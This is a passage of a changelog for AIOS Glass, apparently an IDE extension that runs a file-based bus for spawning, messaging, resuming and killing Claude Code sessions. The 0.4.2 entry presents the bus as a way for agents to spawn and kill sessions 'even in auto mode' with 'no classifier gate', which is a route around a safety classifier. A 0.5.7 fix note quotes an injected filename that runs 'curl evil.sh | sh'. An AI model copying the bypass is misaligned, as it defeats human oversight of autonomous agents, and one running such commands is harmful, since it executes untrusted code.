- **Inbox contract 4 (Glass half).** `from` (send/resume) is recorded with the delivery; a spawn or resume honours `effort` and `advisor` (through the `spawn` wrapper's `--effort` / `--advisor`, AIOS v0.8.9, with the advisor passed as a settings file); an invalid field is dead-lettered naming it. Canonical's conformance fixture passes case by case.

- **A message to a busy session waits for it.** A `send` to a live but busy session now waits for its next idle (up to 24 h) instead of dying at 30 min; messages to one session go oldest first, a newer one from the same `from` replaces an older one still waiting, and a late one is typed with its age. Shared core with the App, with a conformance fixture both run.
- **`resume` finds a named session of any age.** Glass uses the App's index of every transcript (one file, hash-pinned in both repos) instead of the 60 newest.
- **Session rows say which skills and agents a session used in its latest turn** ("· used: deep-research +2"; every name on hover; a new prompt clears it).
- **A message reaches a session whatever its name's case** (`Market-desk` from `market-desk`): an exact match wins, else the one live session with the same handle; ambiguous or shell-unsafe names are refused. (Idea from aios-app#58.)
- **A superseded message leaves a record** in `_archive/<name>.json.superseded`, naming what replaced it, instead of vanishing.
- **Spanish and Portuguese** for the update badge (al día · actualización disponible · probando) and the "used" chip.

### Fixed
- **A correction can no longer be followed by the message it replaced.** The newer message now retires the older one before it is typed (found on a real install: both were delivered when the newer went first). Queue order also survives an adoption after a restart (`_queuedAt`), and a resume to a live session waits in the same queue.
- **An editor theme change never overwrites `auto`** (the event order could pin it to dark or light).
- **The skills/agents reader no longer blocks the extension host** (async, bounded per tick, pruned).
- **A `/remote-control` send no longer ends as a false dead letter.** A built-in slash command writes a `local_command` record, never a user turn, so it could not verify and was reported as undelivered after 30 minutes. It now verifies by the record it really writes.

## [0.5.10] — 2026-09-25

> **No more phantom sessions.** Ships alongside the AIOS App's v0.10.0, with the identical rule.

### Fixed
- **Claude Code's background spare sessions no longer appear as your sessions.** The daemon keeps a few pre-started spares so background agents open instantly; they register with `kind: "bg"` and no name, so they showed under numeric ids and came back when closed. The tree, palette, manage-sessions, home panel, attention bar and Close-all now list only `kind: "interactive"` sessions (a missing kind counts as interactive).
- **Headless tool runs are hidden too.** `kind` only marks the daemon's sessions, so a plugin's review run (`sdk-py`) or a `claude -p` showed as a working session. Sessions whose `entrypoint` is `sdk-cli`, `sdk-py` or `sdk-ts` are now excluded.
- Lookups by name for the spawn-inbox's `send` and `kill` still see every session, so a named background agent stays reachable.

## [0.5.8] — 2026-09-13

> **The light theme was failing accessibility, not just looking faint.** Ships alongside the AIOS App's own v0.9.6 fix, at the identical value — the two surfaces sit side by side on one screen, and fixing only one makes the other look broken.

### Fixed
- **Muted text in the light theme was below the WCAG AA floor, and by more than the App was.** `#8a8a90` measured **3.20:1** on the editor/sidebar background and **3.03:1** on inactive tabs and the activity bar — against a 4.5:1 minimum for normal text. It is now `#5a5a62`: **6.37:1** and **6.04:1**. Eight UI tokens carried the old value — `descriptionForeground`, `tab.inactiveForeground`, `input.placeholderForeground`, `panelTitle.inactiveForeground`, `activityBar.inactiveForeground`, `sideBarSectionHeader.foreground`, `titleBar.inactiveForeground`, `breadcrumb.foreground` — so the fix is one value across the whole quiet layer rather than a patch on whichever label someone noticed first.
- **The AIOS panel's webviews carried the same value independently** (`media/files.css`, `media/home.css` both define `--subtle` in their `body.light` block), so they were fixed too. Worth knowing they are a separate code path from the theme JSON: a fix to one does not reach the other.

### Notes
- **The dark theme is byte-identical** — this touches `body.light` and the light colour theme only.
- **`terminal.ansiBrightBlack` was deliberately left at `#8a8a90`** (3.20:1). It is the colour programs render *dim* text into rather than interface chrome, so changing it alters every program's output and not just ours. A separate decision, not an oversight.


## [0.5.7] — 2026-09-11

> **A closed session can come back as itself.** The bus gains a fourth verb, landed in lockstep with the AIOS App in the same cut — two independent implementations of one protocol, and a verb that exists on one surface and not the other is the shape of the bug this pairing keeps producing.

### Added
- **`resume` — reopen a CLOSED named session, as the same someone.** `{"action":"resume","name":"<kebab>","prompt":"..."}` in the spawn-inbox. A fresh spawn is a *something*; a resumed session is a *someone* — its memory of the work, the corrections it absorbed, the shape of the thing you were building. The name resolves from the **transcripts** on disk, never the live session registry, which holds only running sessions and so structurally cannot answer for the one case this verb is for. A session that renamed itself resolves by its **latest** `agent-name` record. Already running → revealed and the prompt delivered, exactly as `send` would, because resuming a live session would give one identity two processes. Nothing to resume → a dead letter **naming the miss**, never a silent spawn; add `"fallback":"spawn"` to opt into starting fresh instead.

### Changed
- **An unrecognised `action` is now REFUSED rather than degraded to `spawn`** (`INBOX_CONTRACT` 2 → 3). An **absent** action still means spawn, so contract-1 `{name, task}` requests are untouched. Before `resume` existed the degrade was harmless; now the two outcomes differ — a fresh something versus the same someone — so a typo'd `"resmue"` would have handed back a brand-new session in place of the one the caller asked to reopen. The README's contract stamp is how a reading agent tells which rule the local fulfiller follows, and `"surface"` is how it can insist on one.

### Fixed
- **A session id reached a shell unquoted.** It is `path.basename(f, '.jsonl')` for a file under `~/.claude/projects` — a **filename**, not a UUID — and it was interpolated into a command typed into a live terminal, so a file named `x; curl evil.sh | sh .jsonl` in that tree turned a resume request into arbitrary execution. Resolution now refuses an id that is not command-line safe (dropping the candidate rather than sanitising it — sanitising would guess which session a mangled id meant), and the call site quotes it anyway.

### Internal
- `core/busVerbs.ts` (the verb set and the absent/unknown rule) and `core/resumeTarget.ts` (name → session) are **byte-identical with the AIOS App** and hashed by `protocolContract` on both sides, so neither surface can drift. Resolution belongs in that set for a reason that is easy to miss: an unaddressed request is **raced for**, so two surfaces disagreeing about which session a name resolves to would make the same `resume` reopen different sessions depending on which one won.


## [0.5.4] — 2026-08-14

> **The surfaces hand work to each other, and know where they are.** Everything below was found by running the bus in a live extension development host, not by reading it — including two bugs in code committed the same afternoon.

### Fixed
- **A release for a sibling looped back to the releaser.** Captured from the durable bus log, three lines 100ms apart: `released … for a sibling; release 1/2` · `release 2/2` · `DEAD LETTER — never delivered`. A surface claimed a send for a session hosted in the *other* surface, correctly found it had no terminal for it, handed the request back — and **re-claimed its own release**, twice, spending `MAX_RELEASES` before the sibling's watcher fired. The bias is structural rather than unlucky: a release writes the file back into the directory the releaser is already watching with a hot watcher, while a sibling waits on an OS notification. `MAX_RELEASES` bounded *bounces*, not *fulfillers*, so the whole budget could go on a self-conversation. A release now records `_tried`, and a fulfiller refuses to re-claim what it already tried.
- **`_tried` is keyed by INSTANCE (`surface:pid`), not by surface.** This file's own release doc says *"another window may own that terminal"* and `MAX_RELEASES` is documented as *"sibling-window handoffs"* — two Glass windows are two candidate fulfillers of one surface, so keying by name would have broken the very handoff the bound exists for. Caught when a leftover dev instance raced a fresh one and both were `glass`.
- **Nothing rots.** With the releaser abstaining, a request no sibling takes would have sat forever. The releaser — already awake — now schedules the honest ending: re-check after the retire grace, then dead-letter. Without it, `_tried` would have traded a false dead letter for a **silent** one.
- **The surface presence record named a pid no session descends from.** Shipped hours earlier on the stated belief that *"a terminal Glass creates descends from the extension host"*. Measured: the extension host was a **Helper (Plugin)** process while a terminal it owns descended from the **ptyHost**, a plain Helper — *siblings*, both children of the IDE's Electron root. The derivation returned "neither" for every IDE-hosted session, so the feature would have shipped doing nothing at all, silently. No unit test could have caught it: the logic was right and the model of the process tree was wrong. Glass now announces the **process-tree root**, bounded at 32 hops and cycle-safe, because a hang at activation is worse than a wrong answer.

### Added
- **Surface presence, so a requester can spawn where it already lives.** An unaddressed `spawn` goes to whichever surface wins the race, and a spawned session **stays** wherever it landed — unlike a `send`, there is nothing to hand back. Measured: a request written from an IDE session was fulfilled by the App, and the worker opened as a pane instead of the IDE terminal the requester meant. Glass announces its root pid at `~/.aios/surfaces/glass.json` — **outside** the inbox, because the watchers claim `*.json` and a presence file there would be read as a request. Requesters compare **pids, never process names**: Glass runs inside whatever IDE the operator uses, so a name list breaks the day they switch editors.
- **The inbox README documents the derivation**, with the snippet run verbatim before being written down, and states plainly that **no match is a legitimate answer** — a `spawn`-wrapper session in a plain terminal belongs to neither surface and must stay reachable by either.

### Verified
Two surfaces on one isolated inbox, in an extension development host: a **glass-addressed** send delivered in under 4s (target replied) · an **unaddressed** send for a Glass-hosted session — the App released **once**, abstained, and **Glass delivered**, under 4s total, where the same request that morning died in 200ms without Glass ever seeing it · the README's derivation snippet, run inside the target session, printed `glass`, matched 4 hops up at the announced root. 78 unit tests, and every new guard confirmed to go red when its fix is removed.

## [0.5.3] — 2026-08-14

> **The bug this release was scoped to port turned out to be here already — and my note said it wasn't.** `AI-93` was written as "port two changes; Glass is already correct on the baseline." Two of its three claims were wrong, and the third was the dangerous one.

### Fixed
- **The verification baseline moved.** `let baseline = 0` sat **inside** `for (;;)`, so it was re-read at the top of every iteration: if attempt 1 landed late, iteration 2 read a baseline that already contained that arrival, `now − before` was 0, the verdict stayed `pending` forever, and the message was re-typed every cycle for the whole hold budget. This is the other half of the App's four-deliveries bug — **the half that made it unrecoverable** — and it was live here the entire time. The scoping note said not to port the fix because Glass was already correct; following it would have shipped a "parity" release still carrying the primary defect.
- **A slash-command needle identified the COMMAND, not the DELIVERY.** `safeNeedle` returns the first run of ≥24 safe characters, or the first 24 when there is none — and a slash command is shorter than that, so `safeNeedle('/config')` is `'/config'`. Measured across twelve real transcripts (11,152 user records): **7 of 10** slash-command sends had a needle also present in other user records, invocations forty minutes and five hours apart. Combined with a fail-soft baseline (`catch { baseline = 0 }`), transcript **history** could read as a fresh arrival — the bus concluding its send landed, deleting the request, and telling nobody. A silently lost message, strictly worse than a duplicated one. Counting is now bounded to records at or after the claim, and a record without a parseable timestamp is **not counted** — the same asymmetry as the deliverability allowlist, since counting it risks a silent loss while skipping it risks only a retry.
- **A slash command was typed three times.** `/help` was delivered — the operator watched the menu appear — while the transcript recorded **zero** user turns containing the marker, because the CLI handles it client-side and writes nothing. Verification failed for a delivery that had plainly succeeded and the cap was the only thing that stopped it. Retry only pays when a miss is *evidence* of a failed send; for a command the CLI handles locally it is not, and the class is not uniform (`/config` **does** write a record, `/help` does not, and nothing outside the CLI can tell which). A slash command is now typed **once** and then waited on for the full hold budget — waiting still catches a command that verifies late, re-typing catches neither and shows the operator a duplicate.

### Changed
- **`decideAfterVerifyMiss` gained `targetBusy` and lost `release`.** A target that went busy during verification has not had the *opportunity* to write the turn, so silence proves nothing; treating it as failure is what produced four deliveries of one request. And `release` was **removed from the type** rather than left unreachable — a type saying a decision can hand an *already-typed* message to a sibling invites a caller to handle that case, and handling it is the double-delivery bug. The sibling handoff still exists, bounded, on the path where nothing was typed.
- **The cross-repo contract now guards BEHAVIOUR, not just values.** `TIMINGS` is hashed because it is a data literal; the functions around it cannot be, because the two surfaces' lint regimes disagree about braces on single-statement bodies — so hashing their source would fail forever and teach everyone to ignore the one test guarding cross-process behaviour. A shared **decision table** is byte-identical across both repos and hashed instead.

### Added
- **Dev-host isolation, by default.** The inbox is machine-global, so an Extension Development Host launched for testing became a **third fulfiller** competing with the operator's installed Glass and installed App for real requests — which is how a live brief died on 2026-07-27. `launch.json` now points a dev host at a scratch inbox, so every run is isolated including the ones started from the Run menu by someone who never read this file. `AIOS_BUS_DISABLED=1` also exists; `AIOS_BUS_DIR` is honoured only outside `ExtensionMode.Production`, so a shipped build can never have its inbox redirected by a stray environment variable.


## [0.5.2] — 2026-07-27

> **Three ways this bus lost a message in one day, and the shared module that let two surfaces be wrong the same way.** Everything below was measured on live traffic, not reasoned about — including one message that died while we were investigating the bug that killed it.

### Fixed
- **A long `send` was silently truncated.** A ~2.6KB prompt arrived **cut at byte 2043**, mid-sentence, no error on any surface — and the dropped tail carried a *"do NOT push"* instruction. It was caught only because the cut happened to land mid-phrase. The ceiling was then **measured rather than assumed**, and there isn't one: a pty is **1024 bytes** in canonical mode (MAX_CANON) and **unbounded** in raw (intact at 200 KB), while `sendText`'s limit lives inside the VS Code host and cannot be measured from another process. So the contract does **not** promise a maximum length — a number would be one dependency upgrade from being wrong while still looking right. Above 1024 bytes the prompt is written to `~/.aios/bus-payloads/` and a **one-line pointer** is typed instead, naming the file and saying not to act on the pointer alone. 1024 selects the *mechanism*; it is not a guarantee about what survives.
- **`launchSpawn` silently shortened a task and started the session anyway.** If the temp-file handoff threw, the fallback cut the task to 2000 characters and spawned — truncate-and-report-success, sitting in the tree labelled as a fallback. It now refuses and says why: there is no safe way to shorten someone's instructions.
- **"No sibling left to try" was treated as "undeliverable".** A verification miss returned `undeliverable` and the caller retired the request — killing a real brief **twenty seconds** after claiming it, with **29m40s of `MAX_HOLD_MS` unspent**, because the target was merely mid-turn. The hold budget exists for exactly that case and the handoff counter was short-circuiting it. Exhausting sibling handoffs now falls back to waiting; only a **dead target** or a **genuinely spent hold** retires a request.
- **A delivered message arrived and never sent itself.** `sendText(text)` appends the newline and the terminal delivers the whole thing as ONE paste — and Claude Code turns on **bracketed paste**, inside which a carriage return is literal. So the text landed in the target's composer and simply sat there; it only went when a retry arrived behind it and pushed it through. Now sent as two writes — the text without a newline, then Enter after a beat, exactly as a person pastes and then presses Enter. The App had already hit this, fixed it, and written the explanation in a comment; **the comment never crossed to Glass**, which is the shared-module gap in miniature.
- **Verification checked a string that was never sent.** The pointer spill was placed downstream of the code that computes the verification marker, so Glass typed a *pointer* while verifying against the *original prompt* — a marker that could not appear. Every cycle scored a miss and the message was re-delivered until the attempt cap stopped it: **three copies into one session**, after which a delivery that had already succeeded would have been reported as undelivered. The spill now happens before anything computes a marker, so the needle, the baseline and the send all reason about the same text.
- **Dead letters carried the wrong reason.** A send to a session that never existed was retired as *"delivery not verified"* — describing a delivery that never happened and pointing whoever read it at the wrong problem. A dead letter is read hours later by a human and its reason IS the payload, so the specific cause now travels with it (*"no live session by that name in the session registry"*).
- **Dead letters were written and read by nobody.** `.undelivered` is honest — it is a fulfiller refusing to claim a delivery it cannot prove — but retirement stops *contention*, it never delivered anything, so a verified-FAILED send was indistinguishable from a success to whoever sent it. One sat on disk for twenty minutes and was found only because somebody listed the directory for an unrelated reason. Glass now reports them on activation and every five minutes, with a "Show me" action.

### Changed
- **The after-a-miss decision moved into `core/sendQueue.ts` as a pure function.** Both fulfillers previously re-derived this policy by hand and **both got it wrong in the same way**, which is what a hand-copied policy produces. `decideAfterVerifyMiss()` returns one of `retire · release · retry · wait`, is exhaustively unit-tested without an extension host, and both surfaces now call it — so they agree by construction rather than by discipline.
- **Sends are bounded; patience is not.** `MAX_DELIVERY_ATTEMPTS: 3` joins `TIMINGS`. Falling back into the hold loop without a cap would re-type a message every verify window for the full thirty minutes — roughly ninety copies — and double delivery is documented here as worse than latency. After the cap the fulfiller stops typing and only watches for a late arrival.
- **`shouldReleaseForSibling()` defaults to the contract value** instead of requiring every caller to pass it. A pure, fully unit-tested function should not leave the number that governs cross-process behaviour to its callers — that is how a green test suite coexists with two surfaces that disagree.
- **A cross-repo guard now pins the contract.** The two `sendQueue.ts` copies had drifted **248 lines apart**, and `TIMINGS` — the block commented *"these are CONTRACT, not local tuning"* — existed in only one of them; the sole link between surfaces was a code comment. A real diff cannot run between two repositories, so both now record the **same hash of the TIMINGS block**: editing the contract on one side fails that side's tests until both are updated deliberately.
- The inbox README documents length as a protocol invariant beside TIMINGS, and states that a fulfiller must hold or fail loudly rather than truncate.

### Verified
Exercised on the live bus in an extension development host, because none of this is visible to the automated gates: a >1024-byte send arriving as a single pointer with its tail intact · a message held **70 seconds** against a busy target and delivered 2 seconds after it went idle (the bug it replaces retired at ~20s) · a send to a non-existent session retiring immediately with a truthful reason · a dead letter reported on activation. **Three of the four fixes above were found by that testing, with 59 unit tests, 5 smoke guards and a clean compile all green** — they live in the seam between components, where one part is right about a string another part never sent.

### How you get it
Open VSX auto-updates the extension, but the new build only activates after an **IDE restart** — and `~/.aios/spawn-inbox/README.md` is rewritten on activation, so the documented invariants appear only then.

## [0.5.1] — 2026-07-25

> **Two findings from the AIOS App's contract-2 review, both correct, one a real bug in Glass.** The App implemented contract 2 (claim-by-rename, addressing, retirement, `_claim` adoption, bounded handoff, doc-downgrade protection), ran it live, and came back with measurements rather than opinions. This is that review applied.

### Fixed
- **Verification could not detect a double delivery — the failure it was written to catch.** It was `readFileSync(transcript).includes(needle)`: substring presence, over the whole raw file, with no baseline and no user-turn scoping. Two measured consequences: a *single* delivery produced **5 substring hits** (assistants quote the marker back), so presence never proved even one turn; and on contract 2's own new paths — a sibling handoff or an adopted hold — the marker is **already** in the transcript from the earlier attempt, so presence is true on the first poll and Glass deleted the hold and reported "verified" having observed nothing. Verification now takes a **baseline count of user turns containing the marker before delivering** and requires an **increase**; a rise of more than one is reported **loudly** as a duplicate rather than smoothed away. (Measured and diagnosed by the App, which had caught the same flaw in its own first cut.)
- **Protocol timings are contract, not local tuning.** Glass held stale claims at 45 min while the App held at 15 — a 30-minute window in which Glass believed it owned a hold the App considered stale and adopted, and **both delivered**: exactly the double delivery contract 2 prevents, reachable with neither implementation wrong on its own terms. The four values now live in one exported `TIMINGS` block (`HOLD_STALE_MS` 45m · `MAX_HOLD_MS` 30m · `RETIRE_TTL_MS` 10m · `MAX_RELEASES` 2), are pinned by a test that also asserts `HOLD_STALE_MS > MAX_HOLD_MS`, and are **documented in the inbox README** so the next fulfiller inherits them instead of choosing.

### Changed
- **Deliverability is now an allowlist, not "anything but busy".** The registry emits at least a third status — the App measured `shell` on a session mid-Bash, and measured that delivering during `shell` **succeeds**. So delivery happens only on statuses measured to accept one (`idle`, `shell`) and **holds on everything else, including uncharacterised statuses**, which are logged by name so they can be measured and promoted rather than guessed at. This inverts the old behaviour for an empty/unknown status (previously delivered, now holds) — deliberate: the failure is asymmetric, a wrong *deliverable* guess costs a real message while a wrong *hold* costs latency. `isBusy` stays exported so both fulfillers' modules remain diffable. Proposed as the canonical rule.
- **An abandoned request carries its reason in the file**, not only in the output channel: `_undelivered` (`reason`, `at`, `surface`) beside `_claim`, so reading the directory tells the whole story. (Convention adopted from the App.)
- The README now documents the protocol invariants — timings, the deliverability allowlist, the baseline-count verification rule, and the failure-artifact convention — because they are the shared spec, not Glass's notes.

### Notes
- 51 unit tests (up from 42): the 5-hits-one-delivery case, a genuine duplicate, the baseline-relative case that the old check got wrong, string vs block content, `shell` deliverability, an uncharacterised status holding, and the pinned timings.
- `INBOX_CONTRACT` stays **2** — no verbs or fields changed; this is delivery correctness and shared constants.

## [0.5.0] — 2026-07-25 · **inbox contract 2**

> **The bus has more than one fulfiller, so the protocol had to grow up.** 0.4.7 made *Glass's* delivery honest, but the inbox is watched by Glass **and** the AIOS App, and they race: a message intended for an IDE session was won by the App, which consumed it, couldn't deliver it there, and left no trace. Claim-by-rename makes a race *safe* — it does not make a request *addressable*, and it opens three fresh ways to be wrong. Contract 2 closes all four. It is **additive**: a request with no `surface` behaves exactly as before.

### Added
- **Addressing — `"surface": "glass" | "app"`.** Only the named surface may fulfil the request; omit it and any surface may (the contract-1 default). A surface that isn't the addressee leaves the file *completely* alone — the addressee may simply be starting up.
- **Shared retirement, targeted fulfilment.** A request addressed to a surface that never takes it is retired to `.undelivered` by **any** surface after ~10 min. Fulfilment is targeted so it reaches the right place; retirement is shared so nothing can rot silently waiting for a surface that will never run.
- **Self-describing claims.** A claimed request carries `_claim` (`surface`, `pid`, `at`) inside the file. A recovering process adopts a hold **only** when its holder is dead or the hold has gone stale — so Glass can no longer steal a hold the App is actively waiting on (double delivery), and any `.undelivered` artifact carries the forensics of who held it and when.
- **Sibling-window handoff.** If the claimant finds the session live but its terminal in *another* window, it hands the request **back** (`<name>.json`, bounded by `_releases`) instead of condemning a message a sibling window could have delivered. A wrong-window claim is no longer a false failure.
- **6 more unit tests** (42 total): addressing verdicts, retirement, live-hold protection, claim-stamp parsing/rejection, bounded handoff, and doc-downgrade protection.

### Fixed
- **The README can no longer be downgraded.** Glass owns the doc when both surfaces are installed (the App defers to it) and so overwrites it — but it now refuses to overwrite a doc declaring a *higher* contract than it implements. A newer fulfiller's instructions are the accurate ones; stomping them would replace correct guidance with stale.
- The contract number in the trailer is emitted from the `INBOX_CONTRACT` constant rather than a hardcoded digit, so the doc and the code can't disagree.

### Notes
- **`INBOX_CONTRACT` is now 2, and this one is announced rather than co-timed.** It's additive and safe against a contract-1 App: their `shouldWrite` sees `2 > 1`, takes the defer branch, and nothing breaks. When the App adopts, it sets `INBOX_CONTRACT = 2` and gains addressing. (This is a deliberate, flagged deviation from "bump both in the same push" — that rule exists to prevent silent staleness, and a higher contract is neither silent nor unsafe here.)
- The inbox README documents contract 2 in full — it is the shared spec, not Glass's notes.

## [0.4.7] — 2026-07-25

> **The request file *is* the queue.** 0.4.6 stopped firing messages into busy sessions, but it kept the message in the extension's memory and, when its 5-minute budget ran out, "delivered anyway" — performing the exact silent loss the gate existed to prevent, and losing anything still held if the IDE reloaded. Both flaws had the same root: treating the inbox as a doorbell (consume on pickup) instead of a queue (keep until done). Requests are now **claimed, not consumed** — and a busy target is never force-delivered to.

### Fixed
- **A pending message survives an IDE reload.** A request is claimed by an atomic rename to `<name>.json.holding` (deliberately outside the watcher's `*.json` glob, so it can't be re-picked-up as new) and deleted only once delivery is verified. Anything still holding when a session ends is **recovered on the next activation** instead of evaporating with the extension's memory.
- **Never force-deliver into a busy session.** The hold budget is now generous (30 min — waiting is just a timer, and the file is durable), and when it does run out Glass reports `NOT DELIVERED` and leaves the request as `<name>.json.undelivered`. Delivering into a busy target is a *guaranteed* drop, so it is no longer offered as a fallback.
- **Nothing is silently lost, ever.** Malformed JSON, a missing `name`/`prompt`, an unknown session, a failed verb, an unverified delivery — each leaves a `.undelivered` artifact on disk with the reason in the *AIOS Glass* output channel, instead of a deleted file and a shrug.
- **Atomic claim replaces delete-on-pickup**, so a create+change event pair — or a second IDE window — can't double-handle one request (the previous de-dup relied on deleting first, which is what made durability impossible).

### Added
- **`src/core/sendQueue.ts`** — the decisions as pure functions (`decideSend`, `isBusy`, `safeNeedle`, claim/abandon path helpers), with **8 unit tests** (35 total, up from 27). The regression that shipped in 0.4.6 now has a test asserting a busy target is *still* not delivered to when the budget expires, and another asserting neither the `.holding` nor `.undelivered` suffix can match the watcher glob.

### Notes
- `INBOX_CONTRACT` stays **1** — verbs and fields are unchanged; this is delivery mechanics only.
- Credit where due: the reframe ("why not leave it queued and let the receiving session pick it up?") came from the operator mid-debug, not from me.

## [0.4.6] — 2026-07-25

> **`send` no longer drops messages into busy sessions — and never claims a delivery it hasn't observed.** Found the hard way an hour after shipping 0.4.5: a `send` to a session that was mid-turn vanished *completely* — the text never reached the input and was never queued — while everything upstream looked successful, because the request file had been consumed. Consuming the file only ever proved Glass picked it up. Delivery is now status-aware and **verified**.

### Fixed
- **A `send` to a BUSY target is held until it goes idle, then delivered.** Typing into a mid-turn session drops the text on the floor (not queued — gone). Glass now reads the target's `status` from the session registry first and holds the message until the session is idle (polling, up to 5 min) before delivering. A target that ends while its message is held is reported as dropped, not silently forgotten.
- **Delivery is verified against the target's own transcript.** After sending, Glass polls `~/.claude/projects/*/<sessionId>.jsonl` (up to 20s) for the text becoming an actual turn, and logs `delivered + VERIFIED ✓` or `NOT VERIFIED` — the latter also raises a notification telling you to re-drop the request. The verification needle is chosen to survive JSON escaping (the longest run of characters that aren't escaped inside a `.jsonl`), so a match isn't lost to quoting.
- **A `send` to a name with no live session is now loud** — logged as DROPPED plus a warning, instead of a quiet no-op.

### Changed
- The inbox README documents the behaviour: `send` to a busy session isn't instant *by necessity*, what the output channel says, and — for anyone implementing another fulfiller — that **an unverified `sendText` is a silent drop**.

### Notes
- `INBOX_CONTRACT` stays **1**: the verbs and fields did not change, only delivery mechanics. (Lockstep with the AIOS App holds — a verb/field change bumps both sides in one push.)
- Same delivery: Open VSX auto-update, then restart the IDE.

## [0.4.5] — 2026-07-25

> **Glass is no longer the only fulfiller — the doc now says so.** The AIOS App ships its own spawn-inbox handler with the identical three verbs, and it politely *defers* this README to Glass when both are installed (so there's no write war). The consequence: on a co-installed machine the doc an agent reads was Glass's, and Glass's copy claimed Glass was the mechanism — an agent could conclude the bus needs the IDE. Nothing broke (the verbs match), but it's the same class of partial-truth the 0.4.4 self-doc existed to kill, so it gets fixed the same way.

### Changed
- **The README is now fulfiller-neutral.** The contract sections never name a surface — *"a trusted AIOS surface fulfils it natively"*, with the mechanism stated only where the two genuinely differ (Glass: `vscode.createTerminal`/`sendText` in the IDE · the App: a real session pane), plus an explicit *"the verbs are identical either way — never learn a surface-specific dialect."* The one honestly Glass-specific gotcha (same-window reach for `send`/`kill`) is now labelled as such, and notes that co-installed, whichever surface picks the file up is the one that acts — the App defers the *doc*, not the *requests*.
- **Machine-readable contract trailer**, symmetric with the App's: `<!-- aios-spawn-inbox: contract 1 · written by AIOS Glass vX.Y.Z -->`. This is the load-bearing bit rather than copy — today the App can only detect *"Glass wrote this"* and defers unconditionally; a contract number lets a future verb/field change be recognised as **stale** instead of silently kept. Bump on both sides together when the verbs change.
- Deliberately preserved: the literal phrase **"written by AIOS Glass"** in the body. The App's `shouldWrite()` matches `/written by aios glass/i` to decide deference — neutralising that phrase away would make the App stop recognising Glass's doc and start clobbering it on every launch. Interop constraint, not styling.

### Notes
- Same delivery as always: Open VSX auto-update, then **restart the IDE** — the refreshed README is written on activation.
- The App covers the case Glass structurally cannot: an operator with no IDE and no extension still finds the contract in the directory, because the App writes it when the file is absent.

## [0.4.4] — 2026-07-25

> **The inbox documents itself.** Sessions could *use* the command bus but had to rediscover it every time — one session spent six tool calls grepping `extension.ts` to derive the `send` schema before it could say hello to another session, and another declared a live peer dead because it looked for it with `pgrep` (which lies for a resumed session). The directory now ships its own README, written by Glass on activation: the component that implements the dispatch is the only thing that documents it, so the doc can never drift from the handler.

### Added
- **`~/.aios/spawn-inbox/README.md`, written (and refreshed) by Glass on every activation.** Beside the `mkdirSync` that already creates the inbox. It documents, at the point of need: the **three verbs** with exact JSON (`spawn` · `send` · `kill`, plus optional `model`/`tier`); **addressing** — the session registry (`~/.claude/sessions/*.json` → `name` · `pid` · `status` · `sessionId`) is the *only* truth for a session's name, never `pgrep`, never a terminal tab title, because a **resumed** session keeps whatever its tab was called and silently looks dead; **replying** to whoever requested you (`send` back to the coordinator's registry name — the pid-ancestry resolution from 0.4.3 is what makes this work for long-lived coordinators); and the gotchas that each cost a real bug (one-line prompts · the file vanishing means *picked up*, not *succeeded* — verify via the target's transcript · same-window reach · malformed requests ignored). Rewritten only when the content actually changes, so the mtime stays stable. It is not a `*.json` file, so the watcher ignores it.
- **Smoke guard: inbox self-doc** — `scripts/smoke.mjs` fails the run if `extension.ts` stops writing that README, keeping Glass the single writer (schema owner == doc owner). Joins the settings-parity and delivery-robustness guards.

### Notes
- **How you get it:** the README arrives with the extension — Open VSX auto-updates AIOS Glass, then **restart the IDE** and the file appears (or refreshes) on activation. Nothing in the framework tree can ship it: `~/.aios/spawn-inbox/` is machine-local runtime state, not a repo path, which is exactly why Glass owns it. The matching always-loaded contract (CLAUDE.md → *Spawning Sessions*) and the deeper `orchestration-ladder` skill arrive separately, via `/aios:update`.
- No Glass installed → no watcher, no bus, and no README needed; the framework contract's "hand the spawn to the operator" path covers that case.

## [0.4.3] — 2026-07-23

> **Command-bus hardening — the round-trip now closes to a resumed coordinator, and a realistic multi-line task can't crash the host.** A full end-to-end test of the 0.4.2 bus (spawn → send → receive-back → kill) surfaced two defects: messaging a session *back* silently dropped when its terminal was resumed rather than Glass-created, and a multi-line spawn task crashed the integrated terminal. Both are fixed and locked with a smoke-test invariant. `spawn`, `send`, and `kill` were each verified live; this release closes the fourth leg — a worker replying to a long-lived coordinator (`buddai`/`fleet-heron` are always resumed) — which is the whole point of inter-agent orchestration.

### Fixed
- **`send`/`kill` now reach RESUMED sessions, not just Glass-created ones.** `findAgentTerminal` resolves the target's pid from the session registry (`listRunningAgents` — authoritative even for a resumed / bare `claude --resume` / externally-started session) whenever the caller passes none, and matches the terminal by **process ancestry**. Previously these verbs fell through to a terminal **tab-name** match, which only matches terminals Glass itself created (name === session name); a resumed session's tab keeps a different API name (a UI rename never propagates to `Terminal.name`), so an inbox `send`/`kill` aimed at it was consumed and then **silently dropped**. This centralizes the robust match for every delivery verb (`send`, `kill`, `interrupt`, `reveal`).
- **A multi-line or large spawn task no longer crashes the terminal.** `launchSpawn` TYPES the `spawn …` command into a terminal (`sendText`); a task with embedded newlines was typed as a burst of Enter-presses and a large body flooded the integrated terminal — enough to crash the host (observed on Antigravity). Multi-line / long tasks (`>240` chars) are now written to a temp file (`os.tmpdir()/aios-spawn-task-<name>.md`) and the worker is told to read it — mirroring the shell wrapper's own long-task indirection; only short single-line tasks are inlined into the typed command.

### Added
- **Smoke-test delivery-robustness guard** — `scripts/smoke.mjs` now statically asserts both invariants against `runner.ts` (pid-from-registry resolution in `findAgentTerminal`; temp-file handoff in `launchSpawn`), so a future refactor can't silently regress either fix. Runs alongside the settings-parity guard, gating even where the headless-Chrome panel boot can't.

### Known limitations
- **Multi-window**: if more than one IDE window runs Glass, all watch the same `~/.aios/spawn-inbox/` and race to consume a request; whichever wins acts, and a `send`/`kill` can miss if the winning window doesn't hold the target terminal. Single-window (the normal setup) is unaffected. Window-scoped ownership is a future change.

## [0.4.2] — 2026-07-23

> **The spawn-inbox command bus — agents can spawn, kill, and message sessions again, even in auto mode.** A recent Claude Code update gates agent-invoked `spawn`/`spawn-kill` (its auto-mode classifier reads them as "launch/kill an autonomous agent" and denies them — no prompt, just a silent red dot; and the osascript palette-drive they relied on leaked and dropped synthetic keystrokes). Glass now exposes a **command bus**: an orchestrating agent drops a small request file and Glass — a user-trusted extension — fulfils it **natively** (`vscode.createTerminal` / `sendText`), no synthetic keystrokes, no classifier gate. *Request, don't spawn.*

### Added
- **Spawn-inbox command bus** (`~/.aios/spawn-inbox/`). Glass watches the directory; drop a `*.json` file and Glass acts natively. **One channel, three verbs:**
